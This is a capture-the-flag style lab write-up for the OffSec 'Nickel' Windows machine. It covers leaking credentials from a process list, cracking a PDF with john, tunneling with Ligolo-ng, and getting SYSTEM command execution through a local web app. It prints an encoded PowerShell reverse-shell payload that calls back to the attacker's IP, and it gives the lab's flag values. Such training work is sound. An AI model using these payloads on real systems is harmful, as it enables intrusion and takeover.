# Lab Report - Nickel


# Overview 
---
- **Difficulty**: Intermediate
- **Community Rating**: Hard
- **Platform**: Windows 
- **Link**: https://portal.offsec.com/machine/nickel-452/overview/details

## Resolution Summary 
---
An exposed internal web server was exploited to retrieve a list of running processes, one of which specified the `ariah` user's credentials. After gaining a foothold via the SSH server, we retrieved a password-protected PDF - which we cracked open -  that hinted us at an internal web server that allowed us to run OS commands. We exposed the local web server using Ligolo-ng, after which we gained SYSTEM-level RCE, since the application was running under `SYSTEM`'s security context.

# Information Gathering 
---
- First off, we performed an Nmap scan to reveal available services on the target. We noticed two web applications on ports 8089 and 33333: 
```bash
sudo nmap 192.168.234.99 -p- -sCV
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- The web application on port 8089 had 3 buttons that redirected us to another web application:
```bash
http://192.168.234.99:8089/
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- Upon clicking one of the buttons, we get redirected to what seemed an internal resource (given the IP address) on port 33333: 
```bash
http://169.254.164.29:33333/list-current-deployments?
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


# Exploitation 
---
- Having noticed a web application on port 33333 being available earlier, we attempted to access the target directory on the publicly available version of the website. A message specified that we couldn't use GET requests for this resource: 
```bash
http://192.168.234.99:33333/list-current-deployments
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- With that in mind, we captured the GET request with `Burp Suite`, then we changed the request method (to POST). 
- While we did not receive any relevant output for the the other endpoints, sending a POST request to `list-running-procs` allowed us to get the list of running processes, one of which had credentials mentioned: 
```HTTP
POST /list-running-procs HTTP/1.1
Host: 192.168.234.99:33333
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 0


```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- The password happened to be base64 encoded. Therefore we decode it first: 
```bash
echo 'Tm93aXNlU2xvb3BUaGVvcnkxMzkK' | base64 -d
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Then we could authenticated to the SSH server: 
```bash
ariah@192.168.234.99
whoami
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


# Privilege Escalation 
---
- We discovered a directory hosting files from the FTP server, one of which was a PDF file: 
```powershell
cd C:\ftp
ls
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- To transfer the file to our machine, we set up an SMB server: 
```bash
smbserver.py -smb2support share /tmp/test -debug
```

- Then we copied the file over: 
```powershell
copy Infrastructure.pdf \\192.168.45.183\share
```

- The file was password-protected. Thus, we extracted the hash and cracked it: 
```bash
pdf2john Infrastructure.pdf > hash.txt
john --wordlist=~/Downloads/rockyou.txt hash.txt
john hash.txt --show
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- Afterwards, we noticed that the file was mentioning a website that could arguably run commands
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- Knowing that, we confirmed the claim by finding a web application on port 80 running locally: 
```powershell
netstat -ano | findstr TCP
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- We exposed the local service by using Ligolo-ng.
- First, we set up the proxy server: 
```bash
sudo ./proxy -selfcert
interface_create --name ligolo
```

- Next, we transferred the agent to the target using our previous SMB server then we ran it: 
```powershell
copy \\192.168.45.183\share\agent.exe C:\Users\ariah\Desktop\agent.exe
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- Finally, we selected our agent's session, started the tunneling then exposed local services on the target: 
```bash
session
tunnel_start --tun ligolo
interface_add_route --name ligolo --route 240.0.0.1/32
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


- Afterwards, we could confirm SYSTEM-level RCE by typing any OS command after the `?` mark in the URL: 
```bash
http://240.0.0.1/?whoami
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


- To gain a SYSTEM shell session, we began by setting up a listener: 
```bash
penelope -p 80
```

- Then we accessed the following URL to trigger a reverse shell: 
```bash
http://240.0.0.1/?powershell%20-e%20JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADQANQAuADEAOAAzACIALAA4ADAAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA
```
<p align="center">
  <img src="./assets/Screenshots/15.png" />
</p>


- Finally, we retrieved the flags: 
```powershell
cat C:\Users\ariah\Desktop\local.txt; cat C:\Users\Administrator\Desktop\proof.txt; whoami; ipconfig
```

# Trophy 
---
**local.txt → `a8f1c4354f8f5b0449cbd3684207af48`**  

**proof.txt → `deaa3bfe22f223783abc2576adde2923`**
